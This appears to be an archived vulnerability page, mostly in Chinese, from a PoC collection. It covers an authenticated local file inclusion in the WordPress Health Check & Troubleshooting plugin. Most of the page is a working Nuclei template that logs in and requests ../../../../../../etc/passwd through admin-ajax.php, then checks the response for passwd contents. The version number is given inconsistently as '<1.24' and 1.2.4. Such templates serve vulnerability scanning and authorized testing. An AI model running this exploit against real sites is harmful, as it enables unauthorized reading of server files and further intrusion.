---
title: 'health-check-lfi: WordPress Health Check & Troubleshooting <1.24 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress Health Check & Troubleshooting
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/health-check-lfi.yaml
biupoc_url: https://poc.biu.life/ti/nMJgX6u65OSCgdbhkD408nEvDYYYknMNpRWiMHMNDJAoKE9AyQJtp2S5y68SSYGd1zFatLGMe0s84dbYJv2o4_CKJ8JMA2oymzBp8Avuse65xU7D4KyOlFOpBOqlu9E9BMDx0Erx1CN9
references:
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-health-check-troubleshooting-arbitrary-file-disclosure-1-2-3/
- https://wpscan.com/plugin/health-check/
- https://www.synacktiv.com/ressources/advisories/WordPress_Health_Check_1.2.3_Vulnerabilities.pdf
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/health-check/health-check-troubleshooting-171-authenticated-admin-path-traversal
- https://seguridadwp.es/vulnerabilidades-wp/2025/12/cve-2025-64253-health-check-lfi-00233c80
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/health-check-lfi.yaml
- https://plugins.trac.wordpress.org/browser/health-check/trunk/
- https://www.wordfence.com/blog/2025/10/how-to-find-local-file-inclusion-lfi-vulnerabilities-in-wordpress-plugins-and-themes/
---

# health-check-lfi: WordPress Health Check & Troubleshooting <1.24 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/nMJgX6u65OSCgdbhkD408nEvDYYYknMNpRWiMHMNDJAoKE9AyQJtp2S5y68SSYGd1zFatLGMe0s84dbYJv2o4_CKJ8JMA2oymzBp8Avuse65xU7D4KyOlFOpBOqlu9E9BMDx0Erx1CN9) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress Health Check & Troubleshooting
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Health Check & Troubleshooting prior to 1.2.4 is vulnerable to local file inclusion. Exploitation does require authentication.

## PoC

```yaml
id: health-check-lfi

info:
  name: WordPress Health Check & Troubleshooting <1.24 - Local File Inclusion
  author: DhiyaneshDK
  severity: high
  description: WordPress Health Check & Troubleshooting prior to 1.2.4 is vulnerable to local file inclusion. Exploitation does require authentication.
  remediation: Upgrade to version 1.2.4 or later.
  reference:
    - https://wpscan.com/vulnerability/5eecc4a7-0b44-495d-9352-78dccebfc72a
    - https://www.synacktiv.com/ressources/advisories/WordPress_Health_Check_1.2.3_Vulnerabilities.pdf
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-23
  metadata:
    max-request: 2
  tags: lfi,wp,wordpress,wp-plugin,authenticated,lfr,wpscan,vuln

http:
  - raw:
      - |
        POST /wp-login.php HTTP/1.1
        Host: {{Hostname}}
        Origin: {{RootURL}}
        Content-Type: application/x-www-form-urlencoded

        log={{username}}&pwd={{password}}&wp-submit=Log+In&testcookie=1
      - |
        POST /wp-admin/admin-ajax.php?action=wprss_fetch_items_row_action HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        action=health-check-view-file-diff&file=../../../../../../etc/passwd

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "root:.*:0:0:"

      - type: word
        part: header
        words:
          - application/json

      - type: status
        status:
          - 200
# digest: 4a0a0047304502210081d05dddb7a9e80d70be70b915422f8f14f6a8e2aa0e4be51aaaa641fcddc1dd02202cb09168e2d0e67d12c3f6373d9704827ada152cfff31a34728d2cd9f6e83798:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_health-check-lfi-wordpress-health-check-troubleshooting-1-24-local-file-inclusion.yaml`](../../pocs/2025/2025_health-check-lfi-wordpress-health-check-troubleshooting-1-24-local-file-inclusion.yaml)


## 参考链接

- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-health-check-troubleshooting-arbitrary-file-disclosure-1-2-3/
- https://wpscan.com/plugin/health-check/
- https://www.synacktiv.com/ressources/advisories/WordPress_Health_Check_1.2.3_Vulnerabilities.pdf
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/health-check/health-check-troubleshooting-171-authenticated-admin-path-traversal
- https://seguridadwp.es/vulnerabilidades-wp/2025/12/cve-2025-64253-health-check-lfi-00233c80
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/health-check-lfi.yaml
- https://plugins.trac.wordpress.org/browser/health-check/trunk/
- https://www.wordfence.com/blog/2025/10/how-to-find-local-file-inclusion-lfi-vulnerabilities-in-wordpress-plugins-and-themes/
